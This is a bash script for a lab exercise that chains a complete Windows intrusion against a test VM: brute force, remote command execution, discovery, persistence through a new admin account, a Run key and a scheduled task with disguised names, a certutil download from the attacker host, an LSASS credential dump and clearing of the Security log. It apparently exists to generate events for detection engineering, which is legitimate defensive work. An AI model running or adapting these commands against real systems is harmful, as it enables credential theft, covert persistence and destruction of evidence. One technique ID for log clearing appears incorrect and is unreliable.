#!/usr/bin/env bash
# Full attack chain for incident-001 (lab only), run from Kali against win11-victim.
#   brute force -> login -> discovery -> persistence -> credential dump -> log cleared
#
# Usage: KALI_IP=10.10.10.30 ./attack_chain.sh <labuser_password> [target_ip]
#
# Scenario: 'labuser' was wrongly made a local administrator (the root cause in the
# incident report). Before running, on win11-victim:  net localgroup administrators labuser /add
# Steps 3+ run commands remotely with netexec (-x), which itself installs a temporary
# service, so expect extra 7045 events (detection 06) as a bonus.
#
# Step 5 downloads a harmless file from Kali. Start a web server first, in another terminal:
#   mkdir -p /tmp/www && echo "soclab test payload" > /tmp/www/updater.exe && cd /tmp/www && python3 -m http.server 8080
set -euo pipefail
TARGET="${2:-10.10.10.20}"
ADMIN_USER="${ADMIN_USER:-labuser}"
KALI_IP="${KALI_IP:-10.10.10.30}"
NEW_ADMIN_PASS="${NEW_ADMIN_PASS:-Lab-Only-$RANDOM-x!}"   # throwaway, lab only
PASS="${1:?usage: $0 <password> [target]}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
LOG="$HERE/attack_chain_$(date -u +%Y%m%dT%H%M%SZ).log"

case "$TARGET" in 10.10.10.*) ;; *) echo "Refusing: not on soclab network"; exit 1 ;; esac

step() { printf '\n[%s] === %s ===\n' "$(date -u +%FT%TZ)" "$*" | tee -a "$LOG"; }
run()  { nxc smb "$TARGET" -u "$ADMIN_USER" -p "$PASS" --local-auth -x "$1" 2>&1 | tee -a "$LOG"; }

step "1. Brute force (T1110.001)"
"$HERE/bruteforce.sh" "$TARGET" labuser nxc | tee -a "$LOG"

step "2. Valid login with recovered password (T1078)"
nxc smb "$TARGET" -u labuser -p "$PASS" --local-auth | tee -a "$LOG"

step "3. Discovery burst (T1087.001, T1082, T1033, T1016)"
run 'whoami /all & net user & net localgroup administrators & systeminfo & ipconfig /all & netstat -ano'

step "4. Persistence: new admin account + Run key + scheduled task (T1136.001, T1547.001, T1053.005)"
run "net user backup_adm $NEW_ADMIN_PASS /add & net localgroup administrators backup_adm /add"
run 'reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v SecurityHealthUpd /t REG_SZ /d "C:\Users\Public\updater.exe" /f'
run 'schtasks /create /tn "MicrosoftEdgeUpdateCore" /tr "C:\Users\Public\updater.exe" /sc onlogon /ru SYSTEM /f'

step "5. Tool transfer with certutil (T1105)"
run "certutil -urlcache -split -f http://$KALI_IP:8080/updater.exe C:\\Users\\Public\\updater.exe"

step "6. Credential dump: LSASS via comsvcs (T1003.001)"
run 'powershell -c "rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Users\Public\l.dmp full"'

step "7. Cover tracks: clear Security log (T1685.005)"
run 'wevtutil cl Security'

step "Done. Log saved to $LOG"
